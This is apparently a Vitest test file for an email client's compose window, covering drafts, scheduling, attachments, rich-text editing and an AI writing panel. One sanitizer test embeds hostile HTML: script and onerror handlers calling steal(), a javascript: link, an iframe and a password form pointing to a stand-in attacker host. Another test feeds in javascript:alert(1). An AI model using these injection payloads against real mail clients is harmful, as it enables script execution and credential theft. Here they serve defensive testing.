// @vitest-environment jsdom

import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react'
import userEvent from '@testing-library/user-event'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import type { MailAccountSummary, MailDraftRecord, MailDraftResult, MailThreadDetail } from '@shared/types/mail-types'
import { ContextMenuProvider } from '@/ui/ContextMenu'
import MailComposeModal from './MailComposeModal'
import { KeymapProvider } from '@/lib/use-keymap'

const accounts: MailAccountSummary[] = [{
  id: 'account', provider: 'gmail', email: 'me@example.test', displayName: 'Me', color: '#123456', status: 'ready', archived: false,
  signature: 'Aerio User', notifications: true, syncEnabled: true
}]
const result = (status: 'synced' | 'send-pending' | 'scheduled' | 'failed' | 'discarded' | 'discard-queued' = 'synced'): MailDraftResult => ({
  id: 'draft', status, updatedAt: '2026-08-08T10:00:00Z', ...(status === 'failed' ? { error: 'Provider rejected it' } : {})
})
const api = {
  chooseAttachments: vi.fn(async () => [{ id: 'file', name: 'report.pdf', size: 2048, path: 'C:\\files\\report.pdf', mime: 'pdf' }]),
  mail: {
    mail: { suggestRecipients: vi.fn(async () => [{ accountId: 'account', email: 'ada@example.test', name: 'Lovelace, Ada' }]) },
    drafts: {
      save: vi.fn(async () => result()), send: vi.fn(async () => result('send-pending')), schedule: vi.fn(async () => result('scheduled')),
      delete: vi.fn(async () => result('discarded')), stageMessageAttachments: vi.fn(async () => [{ name: 'forwarded.txt', size: 12, path: 'C:\\staged\\forwarded.txt' }])
    }
  }
}

const renderCompose = (props: Partial<React.ComponentProps<typeof MailComposeModal>> = {}) => {
  const callbacks = { onClose: vi.fn(), onSent: vi.fn(), onToast: vi.fn() }
  render(<ContextMenuProvider><MailComposeModal accounts={accounts} {...callbacks} {...props} /></ContextMenuProvider>)
  return callbacks
}
const rowInput = (label: string) => {
  const row = Array.from(document.querySelectorAll<HTMLElement>('.compose-row')).find((item) => item.querySelector('label')?.textContent === label)
  if (!row) throw new Error(`Missing ${label} row`)
  return row.querySelector('input,select') as HTMLInputElement
}
const editor = () => document.querySelector<HTMLDivElement>('.compose-rich-body')!

beforeEach(() => {
  vi.clearAllMocks()
  Object.defineProperty(window, 'aerio', { configurable: true, value: api })
  window.confirm = vi.fn(() => true)
  window.prompt = vi.fn(() => 'https://example.test')
  Object.defineProperty(document, 'execCommand', { configurable: true, value: vi.fn(() => true) })
  api.chooseAttachments.mockResolvedValue([{ id: 'file', name: 'report.pdf', size: 2048, path: 'C:\\files\\report.pdf', mime: 'pdf' }])
  api.mail.drafts.save.mockResolvedValue(result())
  api.mail.drafts.send.mockResolvedValue(result('send-pending'))
  api.mail.drafts.schedule.mockResolvedValue(result('scheduled'))
  api.mail.drafts.delete.mockResolvedValue(result('discarded'))
})

describe('MailComposeModal', () => {
  it('prefills a chosen AI reply above the signature as escaped text without sending, and offers AI drafting only when enabled', async () => {
    const reply: MailThreadDetail = { accountId: 'account', id: 'thread', subject: 'Plan', messages: [{ accountId: 'account', threadId: 'thread', id: 'm1', subject: 'Plan', fromName: 'Ada', fromEmail: 'ada@example.test', to: ['me@example.test'], cc: [], date: '2026-08-08T09:00:00Z', text: 'Hello', html: '', sanitizedHtml: '', labelIds: [], attachments: [] }] }
    renderCompose({ replyTo: reply, initialBody: 'Sounds <b>good</b>' })
    expect(editor().querySelector('b')).toBeNull()
    expect(editor().textContent).toMatch(/^Sounds <b>good<\/b>.*Aerio User/)
    expect(api.mail.drafts.send).not.toHaveBeenCalled()
    expect(screen.queryByTitle('Draft or rephrase with AI')).toBeNull()
  })

  it('opens the AI drafting panel from the toolbar when the feature is on', async () => {
    const ai = { status: vi.fn(async () => ({ enabled: true, provider: 'anthropic', model: 'claude-sonnet-5-5', baseUrl: '', hasApiKey: true, features: { summarize: true, compose: true, replies: true, search: true }, includeSenderDetails: false, secureStorage: true })), cancel: vi.fn() }
    Object.defineProperty(window, 'aerio', { configurable: true, value: { ...api, ai } })
    const user = userEvent.setup()
    renderCompose()
    await user.click(await screen.findByTitle('Draft or rephrase with AI'))
    expect(screen.getByRole('region', { name: 'AI writing assistant' })).toBeInTheDocument()
    expect(screen.queryByRole('checkbox', { name: /Include the email/ })).toBeNull()
  })

  it('saves an unfinished recipient as a draft without surfacing a remote validation prefix', async () => {
    const user = userEvent.setup(), callbacks = renderCompose()
    await user.type(rowInput('To'), 'unfinished recipient')
    await user.type(rowInput('Subject'), 'Work in progress')
    api.mail.drafts.save.mockRejectedValueOnce(new Error("Error invoking remote method 'mail:drafts:save': Error: disk busy"))
    await user.click(screen.getByRole('button', { name: /Save draft/ }))
    await waitFor(() => expect(api.mail.drafts.save).toHaveBeenCalledWith(expect.objectContaining({ to: ['unfinished recipient'], subject: 'Work in progress' })))
    expect(callbacks.onToast).toHaveBeenCalledWith('disk busy')
    expect(screen.getByText('disk busy')).toBeInTheDocument()
  })

  it('validates missing, incomplete, and scheduled recipients before provider calls', async () => {
    const user = userEvent.setup(), callbacks = renderCompose()
    await user.click(screen.getByRole('button', { name: /^Send$/ }))
    expect(callbacks.onToast).toHaveBeenCalledWith('Add at least one recipient')
    await user.type(rowInput('To'), 'unfinished')
    await user.click(screen.getByRole('button', { name: /^Send$/ }))
    expect(callbacks.onToast).toHaveBeenCalledWith('Finish or correct the recipient email addresses before sending')
    await user.clear(rowInput('To')); await user.type(rowInput('To'), 'reader@example.test')
    fireEvent.change(screen.getByLabelText('Scheduled delivery time'), { target: { value: '2020-01-01T10:00' } })
    await user.click(screen.getByRole('button', { name: 'Schedule' }))
    expect(callbacks.onToast).toHaveBeenCalledWith('Choose a scheduled time in the future')
    expect(api.mail.drafts.send).not.toHaveBeenCalled(); expect(api.mail.drafts.schedule).not.toHaveBeenCalled()
  })

  it('queues immediate delivery and reports provider-side send failures', async () => {
    const user = userEvent.setup(), callbacks = renderCompose({ initialTo: 'reader@example.test' })
    await user.click(screen.getByRole('button', { name: /^Send$/ }))
    await waitFor(() => expect(callbacks.onSent).toHaveBeenCalledWith(expect.objectContaining({ status: 'send-pending' })))
    expect(callbacks.onToast).toHaveBeenCalledWith('Message ready to send — use Undo if you need it back')
    expect(callbacks.onClose).toHaveBeenCalled()

    api.mail.drafts.send.mockResolvedValueOnce(result('failed'))
    const failed = renderCompose({ initialTo: 'reader@example.test' })
    await user.click(screen.getAllByRole('button', { name: /^Send$/ }).at(-1)!)
    await waitFor(() => expect(failed.onToast).toHaveBeenCalledWith('Provider rejected it'))
    expect(failed.onClose).not.toHaveBeenCalled()
  })

  it('saves and sends with the editable message-editor shortcuts from any compose field', async () => {
    const callbacks = renderCompose({ initialTo: 'reader@example.test' })
    const editor = document.querySelector('.compose-rich-body') as HTMLElement
    const to = screen.getByPlaceholderText('name@example.com')
    fireEvent.keyDown(editor, { key: 's', code: 'KeyS', ctrlKey: true })
    await waitFor(() => expect(api.mail.drafts.save).toHaveBeenCalledWith(expect.objectContaining({ to: ['reader@example.test'] })))
    expect(api.mail.drafts.send).not.toHaveBeenCalled()
    fireEvent.keyDown(to, { key: 'Enter', code: 'Enter' })
    expect(api.mail.drafts.send).not.toHaveBeenCalled()
    fireEvent.keyDown(to, { key: 'Enter', code: 'Enter', ctrlKey: true })
    await waitFor(() => expect(callbacks.onSent).toHaveBeenCalledWith(expect.objectContaining({ status: 'send-pending' })))
  })

  it('uses a remapped send shortcut and ignores the cleared default', async () => {
    const callbacks = { onClose: vi.fn(), onSent: vi.fn(), onToast: vi.fn() }
    render(<KeymapProvider platform="windows" overrides={{ version: 1, bindings: { 'compose.send': ['Alt+S'] } }}><ContextMenuProvider><MailComposeModal accounts={accounts} initialTo="reader@example.test" {...callbacks} /></ContextMenuProvider></KeymapProvider>)
    const to = screen.getByPlaceholderText('name@example.com')
    fireEvent.keyDown(to, { key: 'Enter', code: 'Enter', ctrlKey: true })
    expect(api.mail.drafts.send).not.toHaveBeenCalled()
    fireEvent.keyDown(to, { key: 'ß', code: 'KeyS', altKey: true })
    await waitFor(() => expect(callbacks.onSent).toHaveBeenCalled())
  })

  it('schedules future delivery and can clear the selected delivery time', async () => {
    const callbacks = renderCompose({ initialTo: 'reader@example.test' })
    fireEvent.change(screen.getByLabelText('Scheduled delivery time'), { target: { value: '2099-08-09T12:30' } })
    expect(screen.getByRole('button', { name: 'Schedule' })).toBeInTheDocument()
    fireEvent.click(screen.getByRole('button', { name: 'Schedule' }))
    await waitFor(() => expect(api.mail.drafts.schedule).toHaveBeenCalledWith(expect.any(Object), new Date('2099-08-09T12:30').toISOString()))
    expect(callbacks.onToast).toHaveBeenCalledWith(expect.stringContaining('Message scheduled for'))
    fireEvent.click(screen.getByRole('button', { name: 'Clear scheduled delivery' }))
  })

  it('adds, de-duplicates, displays, removes, and reports attachment selection failures', async () => {
    const user = userEvent.setup(), callbacks = renderCompose()
    await user.click(screen.getByTitle('Attach files'))
    expect(await screen.findByText('report.pdf')).toBeInTheDocument()
    expect(screen.getByText('2 KB')).toBeInTheDocument()
    await user.click(screen.getByTitle('Attach files'))
    expect(screen.getAllByText('report.pdf')).toHaveLength(1)
    await user.click(screen.getByRole('button', { name: 'Remove report.pdf' }))
    expect(screen.queryByText('report.pdf')).not.toBeInTheDocument()
    api.chooseAttachments.mockRejectedValueOnce(new Error('picker unavailable'))
    await user.click(screen.getByTitle('Attach files'))
    expect(callbacks.onToast).toHaveBeenCalledWith('picker unavailable')
  })

  it('suggests and safely formats recipients containing commas', async () => {
    const user = userEvent.setup()
    renderCompose()
    await user.type(rowInput('To'), 'ada')
    const suggestion = await screen.findByRole('button', { name: /Lovelace, Ada/ }, { timeout: 1000 })
    await user.click(suggestion)
    expect(rowInput('To')).toHaveValue('"Lovelace, Ada" <ada@example.test>, ')
    await user.click(screen.getByRole('button', { name: 'Bcc' }))
    expect(rowInput('Bcc')).toBeInTheDocument()
  })

  it('formats rich text, sanitizes link schemes, and inserts pasted text', async () => {
    const user = userEvent.setup(), callbacks = renderCompose()
    const body = editor()
    Object.defineProperty(body, 'innerText', { configurable: true, writable: true, value: 'Hello' })
    body.innerHTML = '<b>Hello</b>'
    fireEvent.input(body)
    await user.click(screen.getByTitle('Bold'))
    await user.click(screen.getByTitle('Italic'))
    await user.click(screen.getByTitle('Underline'))
    await user.click(screen.getByTitle('Bulleted list'))
    await user.click(screen.getByTitle('Add link'))
    expect(document.execCommand).toHaveBeenCalledWith('createLink', false, 'https://example.test')
    window.prompt = vi.fn(() => 'javascript:alert(1)')
    await user.click(screen.getByTitle('Add link'))
    expect(callbacks.onToast).toHaveBeenCalledWith('Use an https://, http://, or mailto: link')
    fireEvent.paste(body, { clipboardData: { getData: (type: string) => type === 'text/plain' ? 'Plain paste' : '' } })
    expect(document.execCommand).toHaveBeenCalledWith('insertText', false, 'Plain paste')
    expect(screen.getByTitle('Insert table')).toBeInTheDocument()
    expect(screen.getByTitle('Insert image')).toBeInTheDocument()
  })

  it('autosaves an image-only message with its embedded image and reopens it unchanged', async () => {
    vi.useFakeTimers({ shouldAdvanceTime: true })
    try {
      renderCompose()
      const body = editor()
      const image = '<img src="data:image/png;base64,iVBORw==" alt="chart" data-aerio-cid="chart@aerio.local" style="max-width: 100%">'
      Object.defineProperty(body, 'innerText', { configurable: true, writable: true, value: '' })
      body.innerHTML = `<div>${image}</div>`
      fireEvent.input(body)
      await vi.advanceTimersByTimeAsync(1_500)
      await waitFor(() => expect(api.mail.drafts.save).toHaveBeenCalledWith(expect.objectContaining({ html: expect.stringContaining('data-aerio-cid="chart@aerio.local"') })))
      const saved = (api.mail.drafts.save.mock.calls.at(-1) as unknown as [MailDraftRecord])[0]
      document.body.innerHTML = ''
      renderCompose({ draft: { ...saved, status: 'synced', updatedAt: '2026-08-08T10:00:00Z' } })
      expect(editor().querySelector('img')?.getAttribute('data-aerio-cid')).toBe('chart@aerio.local')
      expect(editor().querySelector('img')?.getAttribute('src')).toBe('data:image/png;base64,iVBORw==')
    } finally {
      vi.useRealTimers()
    }
  })

  it('initializes reply-all recipients and forward content while excluding the sender account', async () => {
    const thread: MailThreadDetail = {
      accountId: 'account', id: 'thread', subject: 'Planning', messages: [{
        accountId: 'account', id: 'message', threadId: 'thread', fromName: 'Ada', fromEmail: 'ada@example.test',
        to: ['me@example.test', 'bob@example.test'], cc: ['carol@example.test', 'ada@example.test'], subject: 'Planning',
        messageIdHeader: '<message@example.test>', references: ['<root@example.test>'], date: '2026-08-08T10:00:00Z', text: 'Original', html: '<p>Original</p>', sanitizedHtml: '<p>Original</p>', labelIds: ['INBOX'],
        attachments: [{ id: 'attachment', messageId: 'message', filename: 'forwarded.txt', mimeType: 'text/plain', size: 12 }]
      }]
    }
    const reply = renderCompose({ replyTo: thread, replyAll: true })
    expect(rowInput('To')).toHaveValue('ada@example.test, bob@example.test')
    expect(rowInput('Cc')).toHaveValue('carol@example.test')
    expect(rowInput('Subject')).toHaveValue('Re: Planning')
    fireEvent.click(screen.getByRole('button', { name: /^Send$/ }))
    await waitFor(() => expect(api.mail.drafts.send).toHaveBeenCalledWith(expect.objectContaining({ threadId: 'thread', inReplyTo: '<message@example.test>' })))
    expect(reply.onClose).toHaveBeenCalled()
  })

  it('stages forwarded attachments and discards online or queues discard while offline', async () => {
    const thread = {
      accountId: 'account', id: 'thread', subject: 'Planning', messages: [{
        accountId: 'account', id: 'message', threadId: 'thread', fromName: 'Ada', fromEmail: 'ada@example.test', to: ['me@example.test'], cc: [], subject: 'Planning',
        date: '2026-08-08T10:00:00Z', text: 'Original', html: '', sanitizedHtml: '', labelIds: [], attachments: [{ id: 'a', messageId: 'message', filename: 'forwarded.txt', mimeType: 'text/plain', size: 12 }]
      }]
    } as MailThreadDetail
    const user = userEvent.setup(), callbacks = renderCompose({ replyTo: thread, forward: true })
    expect(rowInput('Subject')).toHaveValue('Fwd: Planning')
    await screen.findByText('forwarded.txt')
    expect(api.mail.drafts.stageMessageAttachments).toHaveBeenCalledWith(expect.any(String), 'account', 'message')
    api.mail.drafts.delete.mockResolvedValueOnce(result('discard-queued'))
    await user.click(screen.getByRole('button', { name: /Discard/ }))
    expect(callbacks.onToast).toHaveBeenCalledWith('Offline — draft will be discarded after reconnecting')
    expect(callbacks.onClose).toHaveBeenCalled()
  })

  it('saves changed content before closing and preserves an existing failed draft state', async () => {
    const draft: MailDraftRecord = {
      id: 'existing', accountId: 'account', to: ['reader@example.test'], cc: [], bcc: [], subject: 'Draft', text: 'Body', attachmentPaths: [],
      status: 'failed', updatedAt: '2026-08-08T10:00:00Z', error: 'Previous failure'
    }
    const user = userEvent.setup(), callbacks = renderCompose({ draft })
    expect(screen.getByText('Previous failure')).toBeInTheDocument()
    await user.type(rowInput('Subject'), ' changed')
    await user.click(screen.getByTitle('Save draft and close'))
    await waitFor(() => expect(api.mail.drafts.save).toHaveBeenCalled())
    expect(callbacks.onClose).toHaveBeenCalled()
  })

  it('preserves remote draft revisions and offers a separate copy after another client changes the draft', async () => {
    const draft: MailDraftRecord = {
      id: 'shared', accountId: 'account', remoteDraftId: 'remote-draft', remoteRevision: 'provider-revision-1',
      to: ['reader@example.test'], cc: [], bcc: [], subject: 'Shared draft', text: 'Body', attachmentPaths: [],
      status: 'synced', updatedAt: '2026-08-08T10:00:00Z'
    }
    const user = userEvent.setup(), callbacks = renderCompose({ draft })
    await user.type(rowInput('Subject'), ' changed')
    api.mail.drafts.save.mockRejectedValueOnce(new Error('This draft changed after it was opened in another mail client. Your version was not overwritten; save it as a copy to keep both versions.'))
    await user.click(screen.getByRole('button', { name: /Save draft/ }))
    await waitFor(() => expect(screen.getByRole('button', { name: /Save as copy/ })).toBeInTheDocument())
    expect(api.mail.drafts.save).toHaveBeenNthCalledWith(1, expect.objectContaining({
      id: 'shared', expectedUpdatedAt: draft.updatedAt, expectedRemoteRevision: 'provider-revision-1'
    }))

    api.mail.drafts.save.mockResolvedValueOnce({ ...result(), id: 'copy', remoteRevision: 'provider-revision-2' })
    await user.click(screen.getByRole('button', { name: /Save as copy/ }))
    await waitFor(() => expect(callbacks.onToast).toHaveBeenCalledWith('Draft saved as a separate copy'))
    expect(api.mail.drafts.save).toHaveBeenNthCalledWith(2, expect.objectContaining({
      expectedUpdatedAt: undefined, expectedRemoteRevision: undefined
    }))
  })

  it('selects plain suggestions into To, Cc, and Bcc replacement and append paths', async () => {
    const user = userEvent.setup()
    api.mail.mail.suggestRecipients.mockResolvedValue([{ accountId: 'account', email: 'bob@example.test', name: '' }])
    renderCompose()
    await user.type(rowInput('To'), 'partial')
    await user.click(await screen.findByRole('button', { name: /bob@example.test/ }))
    expect(rowInput('To')).toHaveValue('bob@example.test, ')

    await user.type(rowInput('Cc'), 'first@example.test; ')
    await user.click(await screen.findByRole('button', { name: /bob@example.test/ }))
    expect(rowInput('Cc')).toHaveValue('first@example.test, bob@example.test, ')

    await user.click(screen.getByRole('button', { name: 'Bcc' }))
    await user.type(rowInput('Bcc'), 'replace-me')
    await user.click(await screen.findByRole('button', { name: /bob@example.test/ }))
    expect(rowInput('Bcc')).toHaveValue('bob@example.test, ')
    await user.click(screen.getByRole('button', { name: 'Bcc' }))
    expect(screen.queryByText('Bcc', { selector: 'label' })).not.toBeInTheDocument()
  })

  it('initializes scheduled drafts, normalizes stored filenames, and runs attachment context actions', async () => {
    const user = userEvent.setup()
    const writeText = vi.fn(async () => undefined)
    Object.defineProperty(navigator, 'clipboard', { configurable: true, value: { writeText } })
    const draft: MailDraftRecord = {
      id: 'scheduled', accountId: 'account', to: [], cc: [], bcc: ['hidden@example.test'], subject: '', text: '', html: '<br>',
      attachmentPaths: ['C:\\files\\0-abcdef1234-report.pdf', ''], status: 'scheduled', deliveryAt: '2099-08-09T12:30:00Z', updatedAt: '2026-08-08T10:00:00Z'
    }
    renderCompose({ draft })
    expect(rowInput('From')).toBeDisabled()
    expect(rowInput('Bcc')).toHaveValue('hidden@example.test')
    expect(screen.getByText('report.pdf')).toBeInTheDocument()
    expect(screen.getByText('attachment')).toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'Schedule' })).toBeInTheDocument()
    fireEvent.contextMenu(screen.getByText('report.pdf').closest('span')!)
    await user.click(screen.getByRole('menuitem', { name: 'Copy filename' }))
    expect(writeText).toHaveBeenCalledWith('report.pdf')
    fireEvent.contextMenu(screen.getByText('report.pdf').closest('span')!)
    await user.click(screen.getByRole('menuitem', { name: 'Remove attachment' }))
    expect(screen.queryByText('report.pdf')).not.toBeInTheDocument()
  })

  it('uses fallback messages for save, picker, forward staging, discard, and send failures', async () => {
    const user = userEvent.setup()
    api.mail.drafts.save.mockResolvedValueOnce({ id: 'draft', status: 'failed', updatedAt: new Date().toISOString() })
    const save = renderCompose({ initialTo: 'reader@example.test' })
    await user.type(rowInput('Subject'), 'Failure')
    await user.click(screen.getByRole('button', { name: /Save draft/ }))
    await waitFor(() => expect(save.onToast).toHaveBeenCalledWith('Draft could not be saved'))
    api.chooseAttachments.mockRejectedValueOnce('picker failed')
    await user.click(screen.getByTitle('Attach files'))
    expect(save.onToast).toHaveBeenCalledWith('Attachments could not be selected')
    window.confirm = vi.fn(() => false)
    await user.click(screen.getByRole('button', { name: /Discard/ }))
    expect(api.mail.drafts.delete).not.toHaveBeenCalled()
    window.confirm = vi.fn(() => true)
    api.mail.drafts.delete.mockRejectedValueOnce('delete failed')
    await user.click(screen.getByRole('button', { name: /Discard/ }))
    expect(save.onToast).toHaveBeenCalledWith('Draft could not be discarded')
    api.mail.drafts.send.mockRejectedValueOnce('send failed')
    await user.click(screen.getByRole('button', { name: /^Send$/ }))
    expect(save.onToast).toHaveBeenCalledWith('Message could not be sent')

    const source: MailThreadDetail = {
      accountId: 'account', id: 'thread', subject: 'Fwd: Existing', messages: [{
        accountId: 'account', id: 'message', threadId: 'thread', fromName: '', fromEmail: 'me@example.test', to: ['other@example.test'], cc: [],
        subject: 'Fwd: Existing', date: '2026-08-08T10:00:00Z', text: 'Original', html: '', sanitizedHtml: '', labelIds: [],
        attachments: [{ id: 'a', messageId: 'message', filename: 'forwarded.txt', mimeType: 'text/plain', size: 12 }]
      }]
    }
    api.mail.drafts.stageMessageAttachments.mockRejectedValueOnce('stage failed')
    const forwarded = renderCompose({ replyTo: source, forward: true })
    await waitFor(() => expect(forwarded.onToast).toHaveBeenCalledWith('Forwarded attachments could not be prepared'))
    expect(screen.getAllByDisplayValue('Fwd: Existing').length).toBeGreaterThan(0)
  })

  it('replies to the original recipients when the latest sender is the current account', () => {
    const source: MailThreadDetail = {
      accountId: 'account', id: 'thread', subject: 'Re: Existing', messages: [{
        accountId: 'account', id: 'message', threadId: 'thread', fromName: 'Me', fromEmail: 'me@example.test', to: ['other@example.test'], cc: [],
        subject: 'Re: Existing', date: '2026-08-08T10:00:00Z', text: '', html: '', sanitizedHtml: '', labelIds: [], attachments: []
      }]
    }
    renderCompose({ replyTo: source })
    expect(rowInput('To')).toHaveValue('other@example.test')
    expect(rowInput('Subject')).toHaveValue('Re: Existing')
  })

  describe('stored draft HTML', () => {
    const stored = (html: string): MailDraftRecord => ({
      id: 'existing', accountId: 'account', to: ['reader@example.test'], cc: [], bcc: [], subject: 'Draft', text: 'Body', html, attachmentPaths: [],
      status: 'synced', updatedAt: '2026-08-08T10:00:00Z'
    })
    // What the rich composer writes: formatting, a link, the inserted table, an embedded picture, a cloud link, the signature block and quoted content.
    const composed = [
      '<div style="text-align: center">Hello&nbsp; <b>bold</b> <i>italic</i> <u>under</u> <strike>struck</strike> <span style="color: rgb(192, 57, 43); background-color: rgb(255, 245, 157); font-family: Georgia, serif; font-size: large">colour</span> <font face="Verdana" color="#c0392b" size="4">legacy</font> &amp; &lt;not a tag&gt; "quoted"</div>',
      '<h2 align="center">Heading</h2><ul><li>one</li></ul><ol><li>two</li></ol><pre>code  spaced</pre><hr>',
      '<div dir="rtl"><a href="https://example.test/a?b=1&amp;c=2" title="Example">link</a> <a href="mailto:ada@example.test">mail</a></div>',
      '<table style="border-collapse: collapse; width: 100%"><colgroup><col span="2" width="50%"></colgroup><tbody><tr><td style="border: 1px solid #c8c8c8; padding: 4px 8px"><br></td><td style="border: 1px solid #c8c8c8; padding: 4px 8px" colspan="2" align="right">Cell</td></tr></tbody></table><div><br></div>',
      '<div><img src="data:image/png;base64,iVBORw==" alt="A &quot;chart&quot;" data-aerio-cid="chart-1@aerio.local" style="max-width: 100%"><img src="data:image/gif;base64,R0lGOD==" alt="" data-aerio-cid="second@aerio.local" width="20" height="10"></div>',
      '<div><a href="https://drive.example.test/f/1?x=1&amp;y=2" title="Google Drive, 2 MB · Anyone with the link can view" data-aerio-cloud-link="google-drive">report.pdf</a> (Google Drive, 2 MB · Anyone with the link can view)</div>',
      '<div data-aerio-signature-spacer=""><br></div><div data-aerio-signature="sig-1">-- <br><b>Ada Lovelace</b><br><span style="color: #123456">Analyst</span></div>',
      '<div data-aerio-quote="forward"><br><br>---------- Forwarded message ----------<br>From: Ada &lt;ada@example.test&gt;<br>Subject: Plan<br><br>Body</div>',
      '<div data-aerio-quote="reply">On Monday Ada wrote:<blockquote style="border-left: 2px solid #cccccc; padding-left: 8px">Earlier <i>text</i></blockquote></div>'
    ].join('')

    it('loads what the composer wrote without changing it, and does not treat loading as an edit', async () => {
      vi.useFakeTimers({ shouldAdvanceTime: true })
      try {
        renderCompose({ draft: stored(composed) })
        expect(editor().innerHTML).toBe(composed)
        expect(editor().querySelector('a[data-aerio-cloud-link]')?.getAttribute('href')).toBe('https://drive.example.test/f/1?x=1&y=2')
        await vi.advanceTimersByTimeAsync(2_000)
        expect(api.mail.drafts.save).not.toHaveBeenCalled()
      } finally {
        vi.useRealTimers()
      }
    })

    it('keeps the meaning of browser-written styles', () => {
      renderCompose({ draft: stored('<div style="text-align: right;"><span style="color: rgb(192, 57, 43); font-size: x-large;">Styled</span></div>') })
      expect(editor().innerHTML).toBe('<div style="text-align: right"><span style="color: rgb(192, 57, 43); font-size: x-large">Styled</span></div>')
    })

    it('filters a draft that did not come from the composer before it reaches the editor, the next save and the mail merge', async () => {
      const user = userEvent.setup()
      const hostile = '<div class="modal-backdrop" id="root" onclick="steal()" style="position: fixed; color: red">Kept text<script>steal()</script><iframe src="https://evil.test"></iframe>' +
        '<img src="https://tracker.test/open.gif" onerror="steal()"><img src="data:image/svg+xml;base64,AAAA"><a href="javascript:steal()" data-aerio-cloud-link="dropbox">link</a>' +
        '<a href="https://ok.test/" data-aerio-cloud-link="x y">ok</a><form action="https://evil.test"><input name="password"></form><div data-aerio-signature="sig-1">-- <br>Me</div></div>'
      renderCompose({ draft: stored(hostile) })
      expect(editor().innerHTML).toBe('<div style="color: red">Kept text<a>link</a><a href="https://ok.test/">ok</a><div data-aerio-signature="sig-1">-- <br>Me</div></div>')
      await user.type(rowInput('Subject'), ' changed')
      await user.click(screen.getByText('Save draft'))
      await waitFor(() => expect(api.mail.drafts.save).toHaveBeenCalledWith(expect.objectContaining({ subject: 'Draft changed', html: editor().innerHTML })))
    })
  })

  describe('unsaved edits', () => {
    const existing: MailDraftRecord = {
      id: 'existing', accountId: 'account', to: ['reader@example.test'], cc: [], bcc: [], subject: 'Draft', text: 'Body', attachmentPaths: [],
      status: 'synced', updatedAt: '2026-08-08T10:00:00Z'
    }

    it('returns to the main window with the edits when its pop-out window closes and the save fails', async () => {
      const child = { document: document.implementation.createHTMLDocument('Popout'), closed: false, focus: vi.fn(), close: vi.fn(), addEventListener: vi.fn(), removeEventListener: vi.fn() }
      const open = vi.spyOn(window, 'open').mockReturnValue(child as unknown as Window)
      try {
        const callbacks = renderCompose({ draft: { ...existing, html: '<div>Body <b>bold</b></div>' } })
        fireEvent.click(screen.getByRole('button', { name: 'Pop out Edit draft' }))
        await waitFor(() => expect(child.document.querySelector('.compose-rich-body')).not.toBeNull())
        expect(editor()).toBeNull()
        const popped = child.document.querySelector<HTMLDivElement>('.compose-rich-body')!
        expect(popped.innerHTML).toBe('<div>Body <b>bold</b></div>')
        popped.innerHTML = '<div>Body <b>bold</b> and more</div>'
        act(() => { popped.dispatchEvent(new Event('input', { bubbles: true })) })
        api.mail.drafts.save.mockRejectedValueOnce(new Error('disk busy'))
        // The user closes the pop-out window itself.
        const closed = child.addEventListener.mock.calls.find(([event]) => event === 'beforeunload')![1] as () => void
        child.closed = true
        act(() => closed())
        const alert = await screen.findByRole('alert')
        expect(alert).toHaveTextContent('disk busy')
        expect(callbacks.onClose).not.toHaveBeenCalled()
        expect(editor().innerHTML).toBe('<div>Body <b>bold</b> and more</div>')
        fireEvent.click(within(alert).getByRole('button', { name: 'Try again' }))
        await waitFor(() => expect(callbacks.onClose).toHaveBeenCalledTimes(1))
        expect(api.mail.drafts.save).toHaveBeenLastCalledWith(expect.objectContaining({ html: '<div>Body <b>bold</b> and more</div>' }))
      } finally {
        open.mockRestore()
      }
    })

    it('stays open when the save before closing throws, then closes after a successful retry', async () => {
      const user = userEvent.setup(), callbacks = renderCompose({ draft: existing })
      await user.type(rowInput('Subject'), ' changed')
      api.mail.drafts.save.mockRejectedValueOnce(new Error("Error invoking remote method 'mail:drafts:save': Error: disk busy"))
      await user.click(screen.getByTitle('Save draft and close'))
      const alert = await screen.findByRole('alert')
      expect(alert).toHaveTextContent('could not be saved')
      expect(alert).toHaveTextContent('disk busy')
      expect(callbacks.onClose).not.toHaveBeenCalled()
      expect(callbacks.onToast).toHaveBeenCalledWith('disk busy')
      // The composer is editable again, with the edits intact.
      expect(screen.getByTitle('Save draft and close')).toBeEnabled()
      expect(rowInput('Subject')).toHaveValue('Draft changed')
      await user.type(rowInput('Subject'), '!')
      await user.click(within(alert).getByRole('button', { name: 'Try again' }))
      await waitFor(() => expect(callbacks.onClose).toHaveBeenCalledTimes(1))
      expect(api.mail.drafts.save).toHaveBeenLastCalledWith(expect.objectContaining({ subject: 'Draft changed!' }))
    })

    it('stays open when the provider reports a failed save and closes only on an explicit discard', async () => {
      const user = userEvent.setup(), callbacks = renderCompose({ draft: existing })
      await user.type(rowInput('Subject'), ' changed')
      api.mail.drafts.save.mockResolvedValue(result('failed'))
      await user.click(screen.getByTitle('Save draft and close'))
      const alert = await screen.findByRole('alert')
      expect(alert).toHaveTextContent('Provider rejected it')
      expect(callbacks.onClose).not.toHaveBeenCalled()

      await user.click(within(alert).getByRole('button', { name: 'Keep editing' }))
      expect(screen.queryByRole('alert')).not.toBeInTheDocument()
      expect(callbacks.onClose).not.toHaveBeenCalled()

      await user.click(screen.getByTitle('Save draft and close'))
      window.confirm = vi.fn(() => false)
      await user.click(within(await screen.findByRole('alert')).getByRole('button', { name: 'Close without saving' }))
      expect(callbacks.onClose).not.toHaveBeenCalled()
      window.confirm = vi.fn(() => true)
      const saves = api.mail.drafts.save.mock.calls.length
      await user.click(within(screen.getByRole('alert')).getByRole('button', { name: 'Close without saving' }))
      expect(callbacks.onClose).toHaveBeenCalledTimes(1)
      // An explicit discard is not followed by another save when the composer unmounts.
      cleanup()
      expect(api.mail.drafts.save).toHaveBeenCalledTimes(saves)
    })

    it('offers to keep a conflicting draft as a copy before closing', async () => {
      const user = userEvent.setup(), callbacks = renderCompose({ draft: existing })
      await user.type(rowInput('Subject'), ' changed')
      api.mail.drafts.save.mockRejectedValueOnce(new Error('This draft changed after it was opened. Your version was not overwritten; save it as a copy to keep both versions.'))
      await user.click(screen.getByTitle('Save draft and close'))
      const alert = await screen.findByRole('alert')
      expect(callbacks.onClose).not.toHaveBeenCalled()
      await user.click(within(alert).getByRole('button', { name: 'Save as copy and close' }))
      await waitFor(() => expect(callbacks.onClose).toHaveBeenCalledTimes(1))
      const copy = (api.mail.drafts.save.mock.calls.at(-1) as unknown as [MailDraftRecord & { expectedUpdatedAt?: string }])[0]
      expect(copy.id).not.toBe('existing')
      expect(copy.expectedUpdatedAt).toBeUndefined()
